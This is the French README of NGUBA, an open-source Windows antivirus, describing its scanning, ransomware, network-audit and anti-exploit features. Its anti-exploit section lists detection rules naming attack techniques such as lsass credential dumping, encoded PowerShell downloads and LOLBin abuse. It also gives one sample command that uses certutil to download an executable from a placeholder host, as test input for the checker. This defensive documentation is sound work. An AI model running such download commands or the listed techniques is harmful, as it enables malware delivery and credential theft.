# NGUBA

Antivirus open source pour Windows, écrit en Rust. Licence Apache 2.0.

Créé par **METSIEM Éric Gabriel**. © 2026 METSIEM Éric Gabriel.

*Nguba* signifie « bouclier » en duala (langue du littoral camerounais). Le logiciel
s'appelait **CUBIC DEFENDER** jusqu'à la version 0.16 : au premier lancement, NGUBA reprend
automatiquement les données de l'ancienne version (configuration, quarantaine, coffre,
journal, réglages) et retire l'ancien service Windows.

> **État : MVP en cours.** Scanner en ligne de commande basé sur
> [YARA-X](https://virustotal.github.io/yara-x/) + service Windows de protection en
> temps réel (analyse des nouveaux fichiers, sans pilote noyau pour l'instant).
> Les exécutables ne sont pas signés : testez-les dans une machine virtuelle.

## Aperçu des interfaces

![Accueil de NGUBA : niveau de sécurité, menaces arrêtées et communications en direct](docs/images/interfaces/accueil.jpg)

Captures de la version 0.24. Cliquez sur une image pour l'agrandir. Les programmes, adresses et alertes visibles sont des données d'exemple.

<table>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/analyse.jpg"><img src="docs/images/interfaces/analyse.jpg" alt="Analyse"></a><br><b>Analyse</b><br>Analyse rapide, complète ou personnalisée, analyses planifiées et contrôle des clés USB.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/protection-avancee.jpg"><img src="docs/images/interfaces/protection-avancee.jpg" alt="Protection avancée"></a><br><b>Protection avancée</b><br>Couches de défense et interventions récentes : documents piégés, rançongiciels, programmes à risque.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/coffre.jpg"><img src="docs/images/interfaces/coffre.jpg" alt="Coffre de documents"></a><br><b>Coffre de documents</b><br>Copies de vos documents, à restaurer après une attaque.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/score.jpg"><img src="docs/images/interfaces/score.jpg" alt="Analyser un programme"></a><br><b>Analyser un programme</b><br>Score de risque expliqué, avec l'avis des deux modèles d'apprentissage.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/bouclier-ia.jpg"><img src="docs/images/interfaces/bouclier-ia.jpg" alt="Bouclier IA"></a><br><b>Bouclier IA</b><br>Défense contre les attaques menées par des agents d'IA : pièges, posture adaptative, mots de passe essayés en rafale.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/assistant.jpg"><img src="docs/images/interfaces/assistant.jpg" alt="Assistant vocal"></a><br><b>Assistant vocal</b><br>Dites « Nguba » puis votre question. La voix est traitée sur l'ordinateur.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/reseau.jpg"><img src="docs/images/interfaces/reseau.jpg" alt="Réseau"></a><br><b>Réseau</b><br>Découverte des appareils et profils de scan, dans le périmètre que vous déclarez.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/reseau-bilan.jpg"><img src="docs/images/interfaces/reseau-bilan.jpg" alt="Bilan de sécurité"></a><br><b>Bilan de sécurité</b><br>Note de A à E, services trouvés, constats et corrections.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/relations.jpg"><img src="docs/images/interfaces/relations.jpg" alt="Relations entre appareils"></a><br><b>Relations entre appareils</b><br>Qui parle à qui sur le réseau local.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/carte.jpg"><img src="docs/images/interfaces/carte.jpg" alt="Carte des menaces"></a><br><b>Carte des menaces</b><br>Pays contactés et adresses présentes dans les listes de blocage.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/intelligence.jpg"><img src="docs/images/interfaces/intelligence.jpg" alt="Intelligence réseau"></a><br><b>Intelligence réseau</b><br>Comportement habituel des programmes et anomalies à examiner.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/anomalie.jpg"><img src="docs/images/interfaces/anomalie.jpg" alt="Anomalie expliquée"></a><br><b>Anomalie expliquée</b><br>Ce qui se passe, pourquoi c'est suspect et que faire.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/confidentialite.jpg"><img src="docs/images/interfaces/confidentialite.jpg" alt="Confidentialité"></a><br><b>Confidentialité</b><br>Trafic par programme, démarrage, caméra et micro.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/bases.jpg"><img src="docs/images/interfaces/bases.jpg" alt="Bases de signatures"></a><br><b>Bases de signatures</b><br>Origine, licence, version et date de chaque base.</td>
  </tr>
  <tr>
    <td width="50%" valign="top"><a href="docs/images/interfaces/theme-violet.jpg"><img src="docs/images/interfaces/theme-violet.jpg" alt="Thème Graphite et violet"></a><br><b>Thème Graphite et violet</b><br>Un des trois thèmes, à choisir en bas du menu.</td>
    <td width="50%" valign="top"><a href="docs/images/interfaces/theme-clair.jpg"><img src="docs/images/interfaces/theme-clair.jpg" alt="Thème clair"></a><br><b>Thème clair</b><br>Le troisième thème est Cobalt, utilisé sur les autres captures.</td>
  </tr>
</table>

## Installation

Téléchargez `Nguba-Setup-x.y.z.exe` depuis la page des releases et lancez-le.
Il installe le logiciel dans `Program Files`, ajoute un raccourci au menu Démarrer
et active la protection en temps réel. La désinstallation (Paramètres > Applications)
retire aussi le service.

Sur Android 8 ou plus récent, prenez `Nguba-x.y.z-arm64.apk` sur la même page (`armv7` pour les anciens téléphones 32 bits).

## Règles de détection et mises à jour

- Règles de base intégrées : EICAR + 1 240 règles
  [ReversingLabs](https://github.com/reversinglabs/reversinglabs-yara-rules) (licence MIT).
- Le service cherche de nouvelles règles toutes les 6 heures. Les paquets sont
  **signés (Ed25519)** : un paquet modifié ou non signé est refusé.
- Mise à jour manuelle : `nguba update` (administrateur) ou le lien
  « Mettre à jour » dans l'interface. `nguba info` affiche la version des règles.
- Base communautaire **YARA Forge** (paquet « core », environ 2 Mo par semaine) :
  règles de Florian Roth (signature-base), ESET, Mandiant, Volexity, Malpedia, etc.
  Le service vérifie la dernière version toutes les 6 heures (une simple redirection)
  et ne télécharge que si elle a changé. Chaque règle est filtrée selon **sa licence** :
  seules sont gardées DRL 1.1, MIT, BSD, Apache 2.0, CC BY 4.0, CC BY-SA 4.0 et CC0
  (pas de GPL, pas de règle sans licence, pas d'usage non commercial), puis les règles
  « suspectes » (score < 75), illisibles par YARA-X ou qui réagissent sur des programmes
  sains de Windows sont écartées. L'auteur de la règle est affiché avec chaque détection
  (exigé par la licence DRL). Fichiers : `%ProgramData%\Nguba\rules\sources\`.
  Désactivation : `nguba-service configure --community-rules off`.
- Non intégrées (licence) : abuse.ch MalwareBazaar / ThreatFox / URLhaus (abonnement payant
  en usage commercial), ClamAV et Yara-Rules (GPL), Elastic (Elastic License 2.0).
- Vue **Bases de signatures** : chaque base, sa licence, sa version, sa date, ses chiffres,
  l'historique des mises à jour et l'emplacement des fichiers.

## Utilisation

```
nguba scan C:\Users\moi\Downloads          analyse un dossier
nguba scan --quarantine C:\chemin          analyse + mise en quarantaine
nguba scan --rules C:\mes-regles C:\chemin  ajoute vos règles .yar
nguba scan --json C:\chemin                 sortie JSON
nguba quarantine list                       liste la quarantaine
nguba quarantine restore <id>               restaure un fichier
nguba quarantine delete <id>                supprime définitivement
```

Codes de sortie : `0` rien trouvé, `1` menace détectée, `2` erreur.

La quarantaine est dans `%ProgramData%\Nguba\Quarantine`
(il faut lancer la console en administrateur, ou passer `--quarantine-dir`).

## Interface graphique

Lancez `nguba-ui.exe` (les trois `.exe` doivent rester dans le même dossier).
Elle permet d'activer ou désactiver la protection, de lancer une analyse rapide ou
d'un dossier, de gérer la quarantaine et de consulter le journal. Les actions
sensibles (service, restauration) demandent l'autorisation administrateur.
L'interface utilise WebView2, déjà présent sur Windows 10 et 11.

Au premier lancement, un **assistant** active la protection, ajoute le réseau local au
périmètre et règle les notifications. L'interface reste ensuite active **près de
l'horloge** (clic droit : ouvrir, analyse rapide, quitter) et se lance avec Windows
(désactivable dans **Réglages**). Elle affiche des **notifications Windows** : menace mise
en quarantaine, rançongiciel bloqué, nouvel appareil sur le réseau, fuite de données
possible, tentative d'arrêt de la protection.

### Autoprotection (sans pilote noyau)

- Le processus du service refuse l'arrêt et l'injection à tout programme non SYSTEM.
- `%ProgramData%\Nguba` (configuration, signatures, journal) n'est modifiable que
  par SYSTEM et les administrateurs ; les utilisateurs peuvent seulement déposer un
  fichier dans la quarantaine.
- Le service est toujours exécuté depuis `%ProgramFiles%\NGUBA` : la version
  portable y copie son programme de service, pour qu'aucun service SYSTEM ne tourne
  depuis un dossier modifiable par un utilisateur.
- S'il est tué, Windows le relance (2 s, 5 s, 30 s) et il note l'incident dans le journal ;
  l'interface affiche une alerte.
- Depuis la 0.18, un arrêt non signalé est **expliqué d'après le journal d'événements de
  Windows** (User32 1074, Kernel-Power 41, EventLog 6008, BugCheck 1001, plantages 1000,
  service 7031/7034) : redémarrage demandé (par qui, quel programme), Windows Update,
  coupure ou bouton maintenu, écran bleu avec son code, plantage de NGUBA, ou arrêt forcé.
  Un arrêt demandé (arrêt de Windows, mise à jour de NGUBA) est noté dès la demande, pour ne
  plus être pris pour une attaque. Le journal de l'interface a un onglet « Arrêts et
  redémarrages ».
- Garde-fou : NGUBA ne tue jamais un processus marqué critique par Windows (cela
  provoquerait un écran bleu).

### Mise à jour de l'application

**Réglages › Mise à jour de l'application** vérifie `nguba-latest.json` sur le dépôt de
mises à jour. Ce fichier est signé avec la même clé Ed25519 que les signatures de virus
et donne l'empreinte SHA-256 de chaque programme. L'interface télécharge, vérifie, puis
`nguba-service app-update` (en administrateur) revérifie la signature et les
empreintes, arrête la protection, remplace les programmes et la relance. Publication :
`nguba-rules-tool app-manifest <version> <dossier des exe> <dépôt de mises à jour> "nouveauté" …`
(variable `RULES_SIGNING_KEY`).

## Anti-rançongiciel (analyse comportementale)

Le service repère un programme qui se comporte comme un rançongiciel, même
inconnu des règles : beaucoup de fichiers modifiés en peu de temps, contenu
devenu chiffré, renommages en `.locked` & co, notes de rançon, et **fichiers-pièges**
cachés (`!nguba-canary.docx`, `~nguba-canary.pdf`) dans les dossiers surveillés.
Le processus responsable est identifié grâce à ETW (journal d'événements du
noyau Windows), arrêté, et son exécutable est mis en quarantaine. Les processus
de Windows et l'Explorateur ne sont jamais arrêtés (alerte seulement).

Réglages dans `config.json` : `behavior`, `canaries`, `kill_ransomware` (tous `true`
par défaut). Un faux rançongiciel inoffensif (`crates/nguba-testtools`, jamais livré)
sert à tester cette protection dans la CI.

## Analyse réseau

L'écran **Réseau** de l'interface (et `nguba net …` en ligne de commande) agit uniquement sur le **périmètre autorisé** : les réseaux et adresses que vous déclarez avoir le droit d'analyser (votre réseau, un client sous mandat, un laboratoire). Toute action, y compris un refus, est inscrite dans un journal d'audit (date, utilisateur Windows, cible, résultat). Une action vise au maximum 4096 adresses ; il n'y a pas de scan « au hasard » d'Internet.

- **Découverte** : ping de chaque adresse puis lecture de la table ARP de Windows (les appareils qui ne répondent pas au ping apparaissent quand même), avec adresse MAC, nom et temps de réponse. Carte du réseau autour de la passerelle.
- **Scan de ports TCP** (connexion complète, sans droits administrateur), avec **identification des services et versions** par nos propres sondes : HTTP (serveur, titre de page), TLS (version, certificat, expiration, auto-signé), SSH, FTP, SMTP, POP3, IMAP, VNC, Telnet, SMB (version, signature exigée ou non), bureau à distance (NLA), MySQL/MariaDB, PostgreSQL, Redis. Faiblesses constatées et ports sensibles signalés.
- **Scan UDP** des ports courants (`--udp top`) : DNS (version), NTP, NetBIOS (nom du poste), SNMP, UPnP, SIP, TFTP, SQL Server Browser, mDNS, Memcached. États : ouvert, fermé, ou « ouvert ou filtré » (pas de réponse).
- **Système probable** (Windows, Linux, iPhone, imprimante, caméra, équipement réseau…) d'après le TTL du ping et les services vus, avec un niveau de confiance. Pas de paquets forgés : pas besoin de Npcap ni des droits administrateur.
- **Connexions actives** : quel programme parle à quelle adresse, filtre « vers Internet ».
- **Capture de paquets** avec **pktmon**, intégré à Windows 10 (2004+) : rien à installer, droits administrateur demandés. Seul le trafic des adresses du périmètre est capturé (un filtre pktmon par entrée, 32 au maximum). Le fichier `.pcapng` est conservé (ouvrable avec Wireshark) et analysé : protocoles, machines qui échangent le plus, conversations, noms DNS demandés, sites HTTPS contactés (nom annoncé en clair dans la connexion), sites HTTP en clair, et alertes (balayage de ports, usurpation ARP, identifiants envoyés en clair, sessions Telnet). Les mots de passe repérés ne sont jamais recopiés dans le rapport.

```
nguba net scope add-local                 # ajoute votre réseau local
nguba net scope add 10.0.0.0/24 --label "Client X, mandat du 12/01"
nguba net discover 192.168.1.0/24
nguba net scan 192.168.1.1 --ports top    # ou all, 1-1024, 22,80,443
nguba net scan 192.168.1.1 --udp top      # ajoute les ports UDP courants
nguba net connections --internet
nguba net capture --seconds 60          # administrateur ; trafic du périmètre
nguba net analyze capture.pcapng        # analyse d'un fichier existant
nguba net audit
```

Périmètre et journal : `%LOCALAPPDATA%\Nguba\net-scope.json` et `net-audit.jsonl`. Une cible hors périmètre est refusée (code de sortie 3).

### Profils, vérifications de sécurité, historique, appareils, traceroute, rapport (0.13)

- **Profils de scan** : `rapide` (ports courants, sans identification), `standard` (ports courants, versions, vérifications), `complet` (65 535 ports TCP + UDP courants), `discret` (4 connexions à la fois, pauses entre les essais : moins visible et sans risque pour un petit équipement). Dans l'interface : cartes à choisir au-dessus des résultats, plus « Personnalisé ».
- **Vérifications de sécurité** sur les services trouvés, à la manière des scripts sûrs de Nmap mais écrites par nous et **non intrusives** (aucune exploitation, aucun essai de mot de passe) : SMBv1, signature SMB, RDP sans NLA, Telnet, FTP anonyme, SSH (version 1, algorithmes faibles), VNC sans mot de passe, Redis / Docker / Elasticsearch ouverts, certificats expirés, bientôt expirés ou auto-signés, anciennes versions de TLS, serveur web (version affichée, liste de dossiers, page par défaut, en-têtes de sécurité, méthode TRACE, `/.git`, `/.env`, `server-status`, phpMyAdmin, Tomcat Manager), SNMP, UPnP, TFTP, amplification UDP. Chaque constat a une gravité (critique, élevée, moyenne, faible, info) et **une correction**. Note globale de A à E.
- **Historique et comparaison** : chaque découverte et chaque scan est gardé (300 au plus, `%LOCALAPPDATA%\Nguba\net-history`). Le résultat indique ce qui a changé depuis le scan précédent de la même cible : appareils apparus ou disparus, ports ouverts ou fermés, versions modifiées.
- **Appareils connus et alerte « nouvel appareil »** : la première découverte sert de référence ; ensuite, un appareil jamais vu (par son adresse MAC) déclenche une alerte. L'interface surveille la table ARP de Windows toutes les 30 s, **sans envoyer de paquet**. Chaque appareil peut être nommé et marqué « fiable » (`devices.json`).
- **Traceroute** (IPv4) vers une adresse du périmètre : routeurs traversés, temps de réponse, pays et opérateur des routeurs publics (base locale).
- **Rapport d'audit** HTML autonome et imprimable en PDF (Ctrl+P) : note, constats et corrections, CVE des logiciels identifiés, évolution, détail par machine.

```
nguba net profiles
nguba net scan 192.168.1.0/24 --profile standard
nguba net scan 192.168.1.10 --profile complet --vulns
nguba net history
nguba net report --vulns                    # rapport du dernier scan
nguba net traceroute 192.168.1.1
nguba net devices                           # appareils connus, nouveaux signalés
nguba net devices --trust 62:4f:a1:0c:3b:9e --label "Téléphone de Paul"
```

## Carte des menaces (OSINT)

La vue **Carte** montre sur une carte du monde où se trouvent les machines avec lesquelles cet ordinateur communique (connexions actives et, au choix, la dernière capture de paquets), avec des liaisons depuis votre pays. Chaque adresse est comparée à des listes publiques d'adresses malveillantes : une correspondance déclenche une alerte qui nomme le programme responsable. L'onglet Réseau › Connexions affiche aussi le pays et l'opérateur de chaque adresse.

Tout est **local et passif** : aucune adresse n'est envoyée à un service en ligne, et il n'y a aucun scan d'Internet.

- **Pays** : base DB-IP « IP to Country Lite » intégrée au programme (hors ligne).
- **Opérateur** (AS) : tables de routage BGP publiques, téléchargées à la demande (~40 Mo).
- **Listes de blocage** : abuse.ch Feodo Tracker (serveurs de commande de botnets), mise à jour automatique une fois par jour (quelques Ko), plus vos **listes personnelles** : fichiers `.txt` (une IP ou un réseau CIDR par ligne) dans `%LOCALAPPDATA%\Nguba\osint\listes-personnelles`.

```
nguba osint status
nguba osint update                     # --lists-only : seulement les listes
nguba osint lookup 8.8.8.8 41.202.219.1
nguba osint map                        # --latest-capture, --capture f.pcapng, --json
nguba osint home CM                    # pays « chez moi » (sinon réglage de Windows)
```

Sources et licences : `crates/nguba-osint/data/SOURCES.txt`. Géolocalisation IP par DB-IP (https://db-ip.com), CC BY 4.0 ; fond de carte Natural Earth (domaine public).

### Vulnérabilités connues (CVE)

```
nguba osint vulns openssh 8.2p1          # CVE d'une version d'un logiciel
nguba net scan 192.168.1.10 --vulns      # scan puis CVE des logiciels repérés
```

Seul le nom du logiciel est envoyé à la base publique NVD (jamais l'adresse scannée) ; la
comparaison des versions se fait sur l'ordinateur, et le résultat est gardé 7 jours. Les CVE
exploitées activement sont signalées grâce au catalogue KEV de la CISA (CC0), téléchargé par
`osint update`. Ce produit utilise l'API NVD mais n'est ni approuvé ni certifié par le NVD.

Pendant une capture de paquets, l'interface affiche en direct les paquets, le débit, les sites
contactés et les protocoles (session ETW du fournisseur Microsoft-Windows-PktMon).

### Analyses rapide, complète, personnalisée et automatiques

```
nguba scan --quick                 # dossiers sensibles, démarrage automatique, programmes lancés
nguba scan --full                  # tous les disques fixes
nguba scan D:\Projets E:\ --exclude D:\Projets\cache --threads 4
nguba scan --quick --list-targets  # affiche seulement les cibles
nguba-service configure --schedule quick --frequency weekly --day 3 --time 12:30 --usb on
```

L'analyse se fait sur plusieurs cœurs (la moitié par défaut). Le service lance l'analyse
planifiée (avec rattrapage si l'ordinateur était éteint) et analyse chaque clé USB ou disque
branché ; les résultats apparaissent dans la vue Analyse de l'interface.

## Confidentialité et fuites de données

```
nguba privacy usage                 # octets envoyés / reçus par programme (relevés par le service)
nguba privacy startup               # programmes au démarrage, avec leur signature
nguba privacy startup-disable "run|user|Run|Nom"   # comme le Gestionnaire des tâches
nguba privacy camera                # dernières utilisations de la caméra et du micro
nguba privacy unsigned              # programmes en cours sans signature valide
nguba privacy signature fichier.exe
nguba firewall block C:\chemin\programme.exe     # administrateur ; unblock, list
nguba-service configure --new-apps on --exfil-mb 50
```

Le service écoute le fournisseur ETW Microsoft-Windows-Kernel-Network : pour chaque
envoi ou réception, Windows donne le processus, la taille et l'adresse distante (jamais
le contenu). Le résumé est écrit toutes les 10 s dans `%ProgramData%\Nguba\net-usage.json`.
Deux alertes vont dans le journal : premier accès à Internet d'un programme
(`new_program_online`, après 10 minutes d'apprentissage à la première mise en route) et
fuite probable (`exfiltration_suspected` : plus de 50 Mo envoyés en 10 minutes, et au
moins 3 fois plus que reçu). La vue « Confidentialité » de l'interface montre tout cela
en direct.

## Intelligence réseau (0.15)

L'interface observe toutes les 5 secondes les connexions de l'ordinateur et relit le cache DNS de
Windows toutes les 30 secondes (sans droits administrateur, sans capture de paquets). Pendant la
première heure, NGUBA **apprend le comportement normal** de chaque programme (pays,
ports, écoutes) ; ensuite il signale les écarts. Les menaces évidentes sont signalées dès le début :

- adresse présente dans une liste de blocage (centres de commande de botnets) ;
- port réputé dangereux (Metasploit 4444, IRC de botnets, Tor, minage, SMB ou Telnet vers Internet…) ;
- **balise** : connexions répétées vers le même serveur à intervalle régulier ;
- **balayage** : un programme contacte 20 machines du réseau local (ou 15 adresses sur un même port) en une minute ;
- programme non signé lancé depuis Téléchargements, Temp, AppData\Roaming… qui va sur Internet ;
- DNS : noms générés par algorithme (DGA), tunnel DNS, DNS dynamique ;
- après l'apprentissage : nouveau pays, nouveau port, nouvelle écoute d'un programme connu.

Chaque anomalie est **expliquée en français simple** (ce qui se passe, pourquoi c'est suspect,
explications sans danger possibles, que faire) et reliée à la technique MITRE ATT&CK
correspondante. La **riposte** est toujours simulée d'abord (effets, commandes exactes du pare-feu,
comment annuler) puis appliquée avec l'accord de l'utilisateur (UAC) : bloquer un programme, bloquer
une adresse, couper Internet en gardant le réseau local, ou isoler complètement l'ordinateur. Chaque
riposte est inscrite au journal d'audit réseau.

```
nguba intel watch --secs 120          # observe 2 minutes et affiche les anomalies
nguba intel status                    # niveau de menace, anomalies à examiner
nguba intel explain <id>              # explication complète
nguba intel set <id> allow            # « c'est normal » : ne plus signaler
nguba intel dns                       # noms du cache DNS et leurs indices
nguba intel respond isolate internet  # SIMULATION (rien n'est modifié)
nguba intel respond block-ip 203.0.113.7 --apply   # exécute (administrateur)
nguba intel respond release --apply   # fin de l'isolement
nguba intel active                    # ripostes en place
```

État appris : `%LOCALAPPDATA%\Nguba\intel\intel-state.json`. Rien n'est envoyé en ligne.

## Protection avancée (0.16)

Ce qui arrête les attaques encore inconnues des règles. Vue « Protection avancée » de l'interface, commande `nguba protect ...`. Tout fonctionne sans pilote noyau : la réaction a lieu une à deux secondes après l'action (voir « Limites »).

- **Coffre de documents et récupération après rançongiciel** (`nguba-monitor/src/vault.rs`) : le service garde une copie de chaque version saine des documents de Documents, Bureau, Images, Musique et Vidéos (5 versions par fichier, 50 Mo par fichier, 5 Go au total par défaut ; un même contenu n'est stocké qu'une fois). Le dossier `%ProgramData%\Nguba\Vault` n'est accessible qu'à SYSTEM et aux administrateurs. Une version au contenu chiffré (en-tête incohérent, texte aléatoire) n'est jamais sauvegardée. Quand un rançongiciel est arrêté, les fichiers qu'il a chiffrés, renommés ou supprimés sont remis dans leur version d'avant l'attaque ; les copies chiffrées et notes de rançon sont mises de côté dans `Vault\remnants`.
- **Garde anti-exploit** (`nguba-behavior/src/exploit.rs`, `nguba-service/src/exploitguard.rs`) : chaque lancement de programme (ETW Microsoft-Windows-Kernel-Process + ligne de commande) est comparé à des règles inspirées de MITRE ATT&CK : document Office/PDF qui lance un interpréteur (T1204.002), suppression des sauvegardes de Windows (T1490), PowerShell caché ou encodé qui télécharge du code (T1059.001, T1027), outils Windows détournés (certutil, mshta, regsvr32, rundll32, bitsadmin, msiexec : T1218), désactivation de Defender/AMSI (T1562.001), faux programme Windows (T1036.005), vol des mots de passe dans lsass (T1003.001), tâche planifiée vers Temp (T1053.005). Gravité critique : arrêt du processus (et du programme parent quand c'est lui qui supprime les sauvegardes, avec quarantaine). Gravité haute : arrêt en option.
- **Score de risque des programmes inconnus** (`nguba-engine/src/risk.rs`) : modèle additif explicable (pas un modèle entraîné), calculé avec le module PE de YARA-X : packer ou code chiffré, section modifiable et exécutable, imports cachés, injection dans d'autres processus, espionnage du clavier, chiffrement + parcours de dossiers, téléchargement, anti-débogage, nom trompeur (`facture.pdf.exe`, caractère U+202E), absence de signature ; une signature valide retire 30 points. Depuis la 0.21 et la 0.23, deux modèles d'apprentissage (arbres de décision LightGBM, `crates/nguba-ml`) ajoutent au plus 30 points : l'un entraîné sur EMBER2024 (programmes de 2023-2024, licence Apache 2.0), l'autre sur SOREL-20M (programmes de 2017-2018). Comprend un modèle entraîné sur le jeu de données SOREL-20M (Sophos-ReversingLabs), utilisé avec l'autorisation écrite de Sophos Limited. Sophos est une marque déposée de Sophos Limited. Alerte à partir de 60/100 pour chaque nouvel exécutable des dossiers surveillés ; quarantaine automatique possible (désactivée par défaut).

```
nguba protect analyze C:\Users\moi\Downloads\setup.exe
nguba protect check-launch --image C:\Windows\System32\certutil.exe --cmd "certutil -urlcache -f http://x/a.exe a.exe"
nguba protect vault-status
nguba protect vault-list --filter rapport
nguba protect vault-restore "C:\Users\moi\Documents\rapport.docx" --version 2 --to C:\temp\rapport.docx   (administrateur)
nguba protect vault-rollback C:\Users\moi\Documents --before 1765360000                                    (administrateur)
nguba-service configure --exploit-block haute --risk-alert 45 --vault-gb 10                                  (administrateur)
```

Limites (sans pilote noyau) : la garde anti-exploit voit le lancement environ une seconde après lui ; le coffre protège la dernière version enregistrée avant l'attaque, pas une modification faite dans les secondes qui précèdent ; un programme lancé en administrateur peut toujours s'attaquer au coffre. Un pilote minifiltre (V1) supprimerait ces limites mais exige un certificat de signature EV et la signature de Microsoft.

## Protection en temps réel (service)

Dans une console **administrateur** :

```
nguba-service install      installe le service (démarrage automatique)
nguba-service start        active la protection
nguba-service status       état du service
nguba-service stop         arrête la protection
nguba-service uninstall    désinstalle
nguba-service console      même chose, mais dans la fenêtre (pour tester)
```

Par défaut, il surveille Téléchargements, Bureau, Documents et Temp de chaque
utilisateur. Tout nouveau fichier y est analysé et mis en quarantaine s'il est
détecté. Fichiers dans `%ProgramData%\Nguba` :

| Fichier | Rôle |
|---|---|
| `config.json` | dossiers surveillés, quarantaine auto, taille max... |
| `events.jsonl` | journal des détections (une ligne JSON par événement) |
| `net-usage.json` | trafic par programme (envoyé, reçu, destinations) |
| `Quarantine\` | fichiers isolés (gérés avec `nguba quarantine ...`) |

Limite connue : sans pilote noyau, l'analyse a lieu juste *après* l'écriture du
fichier. Le pilote prévu en V1 bloquera le fichier *avant* qu'il puisse s'exécuter.

## Tester avec EICAR

Le fichier [EICAR](https://www.eicar.org/download-anti-malware-testfile/) est un faux
virus inoffensif, reconnu par tous les antivirus. Dans une VM, téléchargez `eicar.com`
(Windows Defender peut le supprimer : désactivez la protection en temps réel de la VM
ou ajoutez une exclusion), puis :

```
nguba scan -v C:\dossier-de-test
```

## Organisation du code

| Dossier | Rôle |
|---|---|
| `crates/nguba-engine` | Moteur : compilation des règles YARA-X, analyse, quarantaine |
| `crates/nguba-engine/rules` | Règles intégrées à l'exécutable |
| `crates/nguba-cli` | Exécutable `nguba.exe` (scanner à la demande) |
| `crates/nguba-monitor` | Surveillance des dossiers en temps réel + configuration |
| `crates/nguba-service` | Exécutable `nguba-service.exe` (service Windows) |
| `crates/nguba-net` | Analyse réseau : périmètre, audit, découverte, scan de ports, vérifications de sécurité, historique, appareils connus, traceroute, rapport, capture |
| `crates/nguba-osint` | OSINT : pays et opérateur des IP, listes de blocage, carte des menaces |
| `crates/nguba-privacy` | Confidentialité : trafic par programme, démarrage, caméra et micro, signatures, pare-feu |
| `crates/nguba-intel` | Intelligence réseau : comportement appris, anomalies expliquées, riposte simulée puis appliquée |
| `crates/nguba-ui` | Exécutable `nguba-ui.exe` (interface Tauri, pages dans `ui/`) |
| `tools/logo.svg` | Logo (monogramme « C ») ; `node tools/render_logo.js` puis `python3 tools/make_ico.py` régénèrent les icônes |
| `.github/workflows` | Compilation et tests automatiques sous Windows |

## Compiler

```
cargo test
cargo build --release
```

L'exécutable se trouve dans `target/release/nguba.exe`.
